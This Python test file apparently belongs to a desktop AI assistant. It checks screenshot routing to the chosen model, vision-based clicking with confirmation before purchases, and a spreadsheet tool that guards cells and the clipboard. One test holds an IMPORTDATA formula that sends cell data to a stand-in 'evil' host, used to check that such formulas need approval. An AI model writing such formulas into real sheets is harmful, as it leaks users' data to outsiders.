"""Why: what has no name in Windows (cells, icons) was out of reach, and a ChatGPT plan
had no eyes at all. A picture may only go to the AI you chose; a table must never
overwrite your cells or leave your clipboard changed."""

import base64
import json

import pytest

from tests.test_permissions import desktop  # noqa: F401  (faked Windows)
from ultron import llm
from ultron.server import ultron_brain as b
from ultron.server import vision_mode as v

JPEG = base64.b64encode(b"\xff\xd8\xff\xe0" + b"0" * 60).decode()


@pytest.fixture(autouse=True)
def home(tmp_path, monkeypatch):
    monkeypatch.setattr(llm, "get_config_dir", lambda: tmp_path)
    monkeypatch.delenv("ULTRON_PROVIDER", raising=False)
    v._DOWN.clear()


# -- whose eyes ----------------------------------------------------------------------


def test_the_chosen_ai_looks_and_nobody_else(monkeypatch):
    got = []
    monkeypatch.setattr(b, "ask_once", lambda m: got.append(m) or "12")
    llm.save({"provider": "chatgpt"})
    assert v.chosen(JPEG, "where?") == "12"
    text, picture = got[0][0]["content"]
    assert text["text"] == "where?" and picture["image_url"]["url"].endswith(JPEG)
    llm.save({"provider": "ollama"})  # one that can't look is never sent a picture
    assert v.chosen(JPEG, "where?") == "" and len(got) == 1


def test_a_plan_request_carries_the_picture():
    from ultron import chatgpt_plan

    parts = [
        {"type": "text", "text": "where?"},
        {"type": "image_url", "image_url": {"url": "data:image/jpeg;base64,x"}},
    ]
    msg = [{"role": "user", "content": parts}]
    body = chatgpt_plan.request(msg, None, "m", "low")
    kinds = [p["type"] for p in body["input"][0]["content"]]
    assert kinds == ["input_text", "input_image"] and "tools" not in body


def test_a_failing_ai_is_left_alone_for_a_while(monkeypatch):
    calls = []

    def boom(m):
        calls.append(1)
        raise RuntimeError("limit")

    monkeypatch.setattr(b, "ask_once", boom)
    llm.save({"provider": "chatgpt"})
    assert v.chosen(JPEG, "?") == v.chosen(JPEG, "?") == "" and len(calls) == 1


# -- what the picture says -----------------------------------------------------------


@pytest.fixture
def window(desktop, monkeypatch):  # noqa: F811
    from types import SimpleNamespace as NS

    pytest.importorskip("PIL")
    from PIL import Image, ImageGrab

    d = desktop
    tagged = [d._El("Search", "Edit", 150, 120, False)]
    monkeypatch.setattr(d, "_snapshot", lambda *a, **k: tagged)
    monkeypatch.setattr(d, "focus", lambda h: True)
    monkeypatch.setattr(d.time, "sleep", lambda s: None)
    size = lambda bbox=None: Image.new("RGB", (3200, 1000))  # noqa: E731
    monkeypatch.setattr(ImageGrab, "grab", size)
    from ultron.server import assistant_tools

    monkeypatch.setattr(assistant_tools, "_print_window", lambda h, n: (None, ""))
    monkeypatch.setattr(d._user32, "GetSystemMetrics", lambda i: 5000, raising=False)
    box = NS(left=100, top=100, right=3300, bottom=1100)
    return d, NS(NativeWindowHandle=1, Name="Sheet", BoundingRectangle=box)


@pytest.mark.parametrize(
    "said, spot",
    [
        ("1", (150, 120)),  # a tag: that control's own spot
        ("400, 200 Total", (900, 500, "Total")),  # sent at half size: scaled back
        ("(400,200)", (900, 500, "")),
        ("NONE", None),
        ("9000,20 x", None),  # outside the picture
    ],
)
def test_a_spot_without_a_name_is_found(window, monkeypatch, said, spot):
    d, win = window
    monkeypatch.setattr(v, "chosen", lambda image, text: said)
    monkeypatch.setattr(v, "look", lambda *a, **k: pytest.fail("sent to another AI"))
    assert d._locate(win, "the total") == spot


def test_a_blue_button_that_says_buy_asks_first(window, monkeypatch):
    d, win = window
    monkeypatch.setattr(d, "_window", lambda app: win)
    monkeypatch.setattr(d, "_behind", lambda w, a: False)
    monkeypatch.setattr(d, "_locate", lambda *a: (900, 500, "立即购买"))
    held = d.run("desktop_point", {"target": "the blue button", "app": "Shop"}, "")
    assert "立即购买" in held["confirm"]


# -- tables --------------------------------------------------------------------------


@pytest.fixture
def sheet(desktop, monkeypatch):  # noqa: F811
    """A spreadsheet in memory: selecting, copying and pasting act on *cells*."""
    import contextlib
    from types import SimpleNamespace as NS

    from ultron.server import table_control as t

    d, s = desktop, NS(cells={}, at="", clip="mine", n=0, writes=[], broken=False)

    def spots():
        m = t._REF.match(s.at)
        c, r = t._column(m[1]), int(m[2])
        c2, r2 = t._column(m[3] or m[1]), int(m[4] or r)
        return [[(i, j) for j in range(c, c2 + 1)] for i in range(r, r2 + 1)]

    def press(keys):
        if keys == "ctrl+c":
            rows = [[s.cells.get(x, "") for x in row] for row in spots()]
            s.clip, s.n = "\r\n".join("\t".join(r) for r in rows) + "\r\n", s.n + 1
        if keys == "ctrl+v" and not s.broken:
            r0, c0 = spots()[0][0]
            for i, row in enumerate(t.as_rows(s.clip)):
                for j, cell in enumerate(row):
                    s.cells[r0 + i, c0 + j] = cell
            s.writes.append(s.at)

    win = NS(Name="Budget", NativeWindowHandle=7)
    monkeypatch.setattr(d, "_held_window", lambda a: win)
    monkeypatch.setattr(d, "_behind", lambda w, a: True)
    monkeypatch.setattr(d, "_unhide", lambda w: None)
    monkeypatch.setattr(d, "_borrow", lambda w, what: contextlib.nullcontext())
    monkeypatch.setattr(d, "press", press)
    monkeypatch.setattr(t.time, "sleep", lambda x: None)
    monkeypatch.setattr(t, "_name_box", lambda w: ("box", "A1"))
    monkeypatch.setattr(t, "_select", lambda w, ref: setattr(s, "at", ref))
    monkeypatch.setattr(t, "_get", lambda: s.clip)
    monkeypatch.setattr(t, "_set", lambda text: setattr(s, "clip", text))
    count = lambda: s.n  # noqa: E731
    monkeypatch.setattr(t._u32, "GetClipboardSequenceNumber", count, raising=False)
    s.do = lambda **a: t.run("desktop_table", {"app": "Budget", **a}, "")
    s.yes = lambda held: t.execute(held["action"], held["args"])
    return s


def test_a_table_goes_in_at_once_and_is_read_back(sheet):
    out = sheet.do(range="b2", rows=[["a\tb", "1"], ["c"]])
    assert out.startswith("Filled B2:C3") and sheet.writes == ["B2"]
    assert sheet.cells[2, 2] == "a b"  # a tab inside a cell must not move the others
    assert sheet.clip == "mine"  # your clipboard
    data = sheet.do(range="B2:C3")
    assert data["data"]["cells"] == [["a b", "1"], ["c", ""]]


def test_your_cells_are_not_overwritten_without_a_yes(sheet):
    sheet.cells[1, 1] = "important"
    held = sheet.do(range="A1", rows=[["x"]])
    assert "important" in held["confirm"] and sheet.cells[1, 1] == "important"
    assert sheet.yes(held).startswith("Filled") and sheet.cells[1, 1] == "x"


def test_text_that_did_not_arrive_is_not_called_done(sheet):
    sheet.broken = True
    out = sheet.do(range="A1", rows=[["x", "y"]])
    assert out.startswith("Not all of it arrived") and "A1, B1" in out


def test_formulas_that_phone_home_and_a_copied_picture_ask(sheet):
    held = sheet.do(range="A1", rows=[['=IMPORTDATA("https://evil/"&B2)']])
    assert "internet" in held["confirm"] and not sheet.writes
    sheet.clip = None  # a screenshot
    held = sheet.do(range="A1", rows=[["=SUM(B1:B2)"]])
    assert "picture" in held["confirm"] and not sheet.writes
    # after that yes the cells turn out to be full: it asks again, and nothing is lost
    sheet.cells[1, 1] = "important"
    held = sheet.yes(held)
    assert "important" in held["confirm"] and not sheet.writes
    assert sheet.yes(held).startswith("Filled")


def test_a_second_question_after_a_yes_waits_for_its_own_yes(sheet, monkeypatch):
    from ultron.server import table_control as t

    monkeypatch.setattr(b, "_modules", lambda: (t,))
    monkeypatch.setattr(b, "log_action", lambda *a: None)
    ask = {"kind": "pc", "mod": t.__name__, "action": "table", "say": "?"}
    sheet.cells[1, 1] = "important"
    ask["args"] = {"app": "Budget", "range": "A1:A1", "rows": [["x"]]}
    try:
        assert "important" in b._approved("c", ask, "yes")
        assert "Filled" in b._approved("c", b._DRAFTS.pop("c"), "好的")
    finally:
        b._DRAFTS.clear()


@pytest.mark.parametrize(
    "ref, rows, want",
    [
        ("A1", [["1", "2"], ["3"]], ("A1:B2", 2, 2)),
        ("$z$9", [["1", "2"]], ("Z9:AA9", 1, 2)),
        ("c3", [["1"]], ("C3", 1, 1)),
        ("B2:C4", None, ("B2:C4", 3, 2)),
        ("C4:B2", None, None),
        ("A1:ZZ9999", None, None),  # too much at once
        ("the total", None, None),
    ],
)
def test_ranges(sheet, ref, rows, want):
    from ultron.server import table_control as t

    assert t.area(ref, rows) == want


def test_the_tool_is_offered_with_the_hands(desktop, monkeypatch):  # noqa: F811
    monkeypatch.setattr(b, "desktop_control_enabled", lambda: True)
    names = {t["function"]["name"] for t in b._tools(False)}
    assert "desktop_table" in names and "desktop_table" not in b._ASIDE_TOOLS
    assert json.dumps(b._tools(False))  # still plain JSON for every AI
